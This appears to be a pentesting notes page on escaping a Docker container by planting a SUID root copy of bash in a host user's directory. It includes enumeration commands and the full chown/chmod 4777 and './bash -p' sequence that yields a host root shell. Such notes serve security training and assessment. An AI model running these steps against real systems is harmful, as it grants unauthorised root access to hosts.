---
title: "Docker SUID Permission Manipulation | Linux Privilege Escalation"
description: >-
  Docker Escape (SUID Permission Manipulation) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: docker
layout:
  title:
    visible: true
---

# Docker SUID Permissions

## What It Is

Docker escape paths abuse container misconfiguration, mounted host resources, default credentials, reused passwords, or excessive container privileges. The objective is to move from the container context to host-level access. This specific page focuses on **Docker Escape (SUID Permission Manipulation)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
id
cat /proc/1/cgroup
mount
ls -la /var/run/docker.sock 2>/dev/null
```

## Examples
## Bash SUID from the Docker

Since in the Docker container we are root, we will copy the bash binary from the normal host of the machine into the home directory of `augustus`:

```
cp /bin/bash .
```

<figure><img src="../../.gitbook/assets/image (1301).png" alt="" width="556"><figcaption></figcaption></figure>

From the root of the Docker, we will allow the root group for this bash file and SUID permissions to run as root:

```bash
chown root:root bash
chmod 4777 bash
```

We return to the SSH and see:

`-rwsrwxrwx 1 root root 1234376 Oct 28 11:35 bash`

<figure><img src="../../.gitbook/assets/image (1302).png" alt=""><figcaption></figcaption></figure>

`./bash -p`
